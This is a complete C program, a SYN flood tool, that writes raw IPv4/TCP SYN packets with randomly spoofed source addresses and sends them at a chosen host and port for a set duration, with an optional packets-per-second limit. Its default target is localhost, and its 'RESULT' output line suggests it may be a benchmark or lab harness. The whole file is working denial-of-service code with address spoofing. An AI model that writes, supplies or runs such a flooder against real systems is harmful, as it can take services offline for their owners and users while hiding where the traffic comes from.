#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <netinet/ip.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#define TCP_SYN 0x02

struct tcp_header {
    uint16_t source;
    uint16_t dest;
    uint32_t seq;
    uint32_t ack_seq;
    uint8_t doff_res;
    uint8_t flags;
    uint16_t window;
    uint16_t check;
    uint16_t urg_ptr;
};

struct pseudo_header {
    uint32_t source;
    uint32_t dest;
    uint8_t zero;
    uint8_t protocol;
    uint16_t tcp_len;
};

static uint32_t rng_state;

static uint32_t random_u32(void) {
    rng_state ^= rng_state << 13;
    rng_state ^= rng_state >> 17;
    rng_state ^= rng_state << 5;
    return rng_state;
}

static uint16_t checksum(const void *data, size_t length) {
    const uint16_t *words = data;
    uint32_t sum = 0;
    while (length > 1) {
        sum += *words++;
        length -= 2;
    }
    if (length) {
        sum += *(const uint8_t *)words;
    }
    while (sum >> 16) {
        sum = (sum & 0xffffu) + (sum >> 16);
    }
    return (uint16_t)~sum;
}

static double now_seconds(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1000000000.0;
}

int main(int argc, char **argv) {
    const char *dst_text = "127.0.0.1";
    int dst_port = 23;
    double duration = 15.0;
    long rate_limit = 0;

    if (argc > 1) dst_text = argv[1];
    if (argc > 2) dst_port = atoi(argv[2]);
    if (argc > 3) duration = atof(argv[3]);
    if (argc > 4) rate_limit = atol(argv[4]);

    uint32_t dst_addr = inet_addr(dst_text);
    if (dst_addr == INADDR_NONE) {
        fprintf(stderr, "invalid destination address: %s\n", dst_text);
        return 1;
    }

    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        perror("socket");
        return 1;
    }
    int one = 1;
    if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        perror("setsockopt");
        close(sock);
        return 1;
    }

    struct sockaddr_in destination = {
        .sin_family = AF_INET,
        .sin_port = htons((uint16_t)dst_port),
        .sin_addr.s_addr = dst_addr,
    };

    unsigned char packet[sizeof(struct iphdr) + sizeof(struct tcp_header)];
    rng_state = (uint32_t)(time(NULL) ^ getpid() ^ (uintptr_t)&packet);
    if (rng_state == 0) rng_state = 0x9e3779b9u;

    unsigned long long sent = 0;
    const double started = now_seconds();
    const double deadline = started + duration;
    printf("C SYN FLOOD dst=%s:%d duration=%.1fs pps_limit=%ld\n",
           dst_text, dst_port, duration, rate_limit);
    fflush(stdout);

    while (now_seconds() < deadline) {
        uint32_t src_addr = random_u32();
        if ((src_addr & 0xff000000u) == 0 || src_addr == dst_addr) {
            src_addr ^= 0x01010101u;
        }
        uint16_t src_port = (uint16_t)(1024u + (random_u32() % 64511u));
        uint32_t seq = random_u32();

        memset(packet, 0, sizeof(packet));
        struct iphdr *ip = (struct iphdr *)packet;
        struct tcp_header *tcp = (struct tcp_header *)(packet + sizeof(struct iphdr));

        ip->version = 4;
        ip->ihl = 5;
        ip->tos = 0;
        ip->tot_len = htons(sizeof(packet));
        ip->id = htons((uint16_t)random_u32());
        ip->frag_off = 0;
        ip->ttl = 64;
        ip->protocol = IPPROTO_TCP;
        ip->saddr = src_addr;
        ip->daddr = dst_addr;
        ip->check = checksum(ip, sizeof(struct iphdr));

        tcp->source = htons(src_port);
        tcp->dest = htons((uint16_t)dst_port);
        tcp->seq = htonl(seq);
        tcp->ack_seq = 0;
        tcp->doff_res = 5 << 4;
        tcp->flags = TCP_SYN;
        tcp->window = htons(65535);
        tcp->check = 0;
        tcp->urg_ptr = 0;

        struct pseudo_header pseudo = {
            .source = src_addr,
            .dest = dst_addr,
            .zero = 0,
            .protocol = IPPROTO_TCP,
            .tcp_len = htons(sizeof(struct tcp_header)),
        };
        unsigned char pseudo_packet[sizeof(pseudo) + sizeof(struct tcp_header)];
        memcpy(pseudo_packet, &pseudo, sizeof(pseudo));
        memcpy(pseudo_packet + sizeof(pseudo), tcp, sizeof(struct tcp_header));
        tcp->check = checksum(pseudo_packet, sizeof(pseudo_packet));

        if (sendto(sock, packet, sizeof(packet), 0,
                   (struct sockaddr *)&destination, sizeof(destination)) < 0) {
            if (errno != EPERM && errno != ENOBUFS) {
                perror("sendto");
                break;
            }
        }
        sent++;

        if (rate_limit > 0) {
            double expected = started + (double)sent / (double)rate_limit;
            double current = now_seconds();
            if (expected > current) {
                struct timespec pause = {
                    .tv_sec = (time_t)(expected - current),
                    .tv_nsec = (long)(((expected - current) -
                                      (time_t)(expected - current)) * 1000000000.0),
                };
                nanosleep(&pause, NULL);
            }
        }
    }

    double elapsed = now_seconds() - started;
    printf("RESULT c sent=%llu elapsed=%.3fs pps=%.1f\n",
           sent, elapsed, (double)sent / elapsed);
    close(sock);
    return 0;
}
